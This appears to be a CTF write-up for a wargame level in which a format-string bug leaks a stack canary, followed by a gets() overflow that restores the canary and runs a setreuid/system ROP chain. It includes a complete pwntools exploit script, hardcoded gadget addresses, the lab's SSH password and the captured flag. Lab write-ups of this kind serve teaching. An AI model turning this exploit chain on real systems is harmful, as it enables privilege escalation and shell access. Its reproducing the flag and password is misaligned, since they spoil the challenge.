# RainFall level06 — `3jane` (Format-String Canary Leak + ret2libc)

- **Goal**: As `level06`, obtain `/home/flag06/.pass` (uid 1023).
- **Flag**: `c1t0kg9pklac7x4c7sn7iqgfppkz4usq`
- **Two vulnerabilities**: format string in `log_request` + `gets` overflow in `authenticate`.
- **Technique**: leak the **stack canary** via format string → restore the canary during the overflow + ROP (`setreuid`+`system`).
- **New barrier**: stack canary. Chain two vulnerabilities in a single process.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | **Present** | A naive overflow dies via `__stack_chk_fail` |
| NX | Enabled | ret2libc |
| PIE | None | Addresses fixed |
| CET | CPU lacks → not enforced | ROP possible |
| ASLR | Disabled | libc base `0x7ffff7c00000` |

Flow: `main → log_request(format) → authenticate(gets+canary) → display_vault`.

---

## 2. The Two Vulnerabilities

```c
// log_request — format string
char buf[0x50];  fgets(buf, 0x40, stdin);  printf(buf);   // *** %n/%p ***

// authenticate — gets overflow + canary
char buf[0x90];  gets(buf);   // canary at rbp-0x8
```

**buf → canary = 0x90 - 0x8 = 136 bytes.** (Auth outcome irrelevant — it returns even when denied.)

### Stack diagram — frame of `authenticate` at `gets()`

```
 high addr ┌────────────────────────┐
           │ ROP chain               │ ◄── setreuid(1023,1023); system("/bin/sh")
  rbp+0x08 ├────────────────────────┤ ◄── return address
  rbp+0x00 │ saved RBP      (8)       │ ◄── b"B"*8
  rbp-0x08 │ stack canary   (8)       │ ◄── p64(canary)   ← must equal the leaked value
           ├────────────────────────┤        (leaked first via log_request printf %15$p)
  rbp-0x90 │ buf (to canary = 136)   │ ◄── b"A"*136   gets() ▲
 low addr  └────────────────────────┘

payload = b"A"*136 + p64(canary) + b"B"*8 + rop
```

The canary is random **per process**, so the leak and this overflow must happen in
the **same** process — restoring the exact leaked value makes `__stack_chk_fail`
pass and the overwritten return address runs the ROP chain.

---

## 3. Stage 1 — Leak the canary

```bash
echo '%15$p' | ./3jane   # Logging: 0x....00  (low byte 00 + random = canary)
```
- Our input (the ASCII of `%p %p`) shows up at `%6$` → input is the 6th arg.
- `%15$p` = canary (differs each run, low byte `00`), `%16$`=saved rbp, `%17$`=near return.

---

## 4. Stage 2 — Overflow with canary restored + ROP

```
[ 136 bytes "A" ][ leaked canary 8 ][ saved rbp 8 ][ ROP chain ]
```

ROP (same as level05, setreuid first):
```
pop rdi; 1023 ; pop rsi; 1023 ; setreuid ; pop rdi; &"/bin/sh" ; system
```
Gadgets/symbols (hardcoded, ASLR off): `pop rdi`=`0x7ffff7d0f84b`, `pop rsi`=`0x7ffff7d10b3d`, `setreuid`=`0x7ffff7d27330`, `system`=`0x7ffff7c58750`, `/bin/sh`=`0x7ffff7dcc42f`.

> **Key constraint**: the canary is **random per process** → leak and use it in the **same process** (one `shell.process`). pwntools `recvuntil` on the prompts keeps the two stages in sync.
>
> **Random-canary flakiness**: ~20% of runs the canary contains a `0x0a`, which `gets()` truncates → that run fails. This is inherent (single-shot, no retry loop); `run_all.sh` retries to absorb it.

---

## 5. Exploit

```python
import re
from pwn import *
context.clear(arch='amd64', os='linux')
context.timeout = 15

RDI_GADGET = 0x7ffff7d0f84b   # pop rdi ; ret
RSI_GADGET = 0x7ffff7d10b3d   # pop rsi ; ret
RET_GADGET = 0x7ffff7d0f84c   # ret  (movaps alignment)
SETREUID   = 0x7ffff7d27330
SYSTEM     = 0x7ffff7c58750
BIN_SH     = 0x7ffff7dcc42f
UID, PAD   = 1023, 136

rop  = p64(RDI_GADGET) + p64(UID) + p64(RSI_GADGET) + p64(UID) + p64(SETREUID)
# rop += p64(RET_GADGET)   # alignment: add this line if system segfaults (0 needed here)
rop += p64(RDI_GADGET) + p64(BIN_SH) + p64(SYSTEM)

shell = ssh(host='localhost', user='level06', port=4242,
            password='67aaawdq0zcaaf3x57yh6irhvyjv3vs5')
io = shell.process(['/home/level06/3jane'], env={})

# 1) format-string leak of the canary (same process, since it is per-process)
io.recvuntil(b'Request ID:')
io.sendline(b'%15$p')
io.recvuntil(b'Logging:')
canary = int(re.search(rb'0x[0-9a-fA-F]+', io.recvline()).group(), 16)

# 2) gets() overflow: restore the canary, then ROP
io.recvuntil(b'Access code:')
io.sendline(b'A'*PAD + p64(canary) + b'B'*8 + rop)

io.sendline(b'cat /home/flag06/.pass; exit')
print(io.recvall(timeout=5).decode(errors='replace'))
```

**Result:**
```
[+] canary = 0xfd82bc3df92ecd00
uid=1023(flag06) gid=1009(level06) ...
c1t0kg9pklac7x4c7sn7iqgfppkz4usq
=== DONE ===
```

---

## 6. Likely Q&A

- **How is the canary bypassed?** → Leak it via format string and restore the same value during the overflow → passes `__stack_chk_fail`.
- **Why in one process?** → The canary is per-process random → no `echo` pipe; interactive required.
- **Identifying the canary?** → In the `%N$p` dump, the random value whose low byte is `00`.
- **Why setreuid?** → Same as level05, to block dash's euid drop.

## References
- Canary bypass: https://ir0nstone.gitbook.io/notes/types/stack/canaries
- Format-string leak: https://axcheron.github.io/exploit-101-format-strings/

> **Fact-check**: canary position (`%15$p`), padding (136), libc offsets, flag06 uid (1023) — measured on this machine (ASLR off, glibc 2.39).
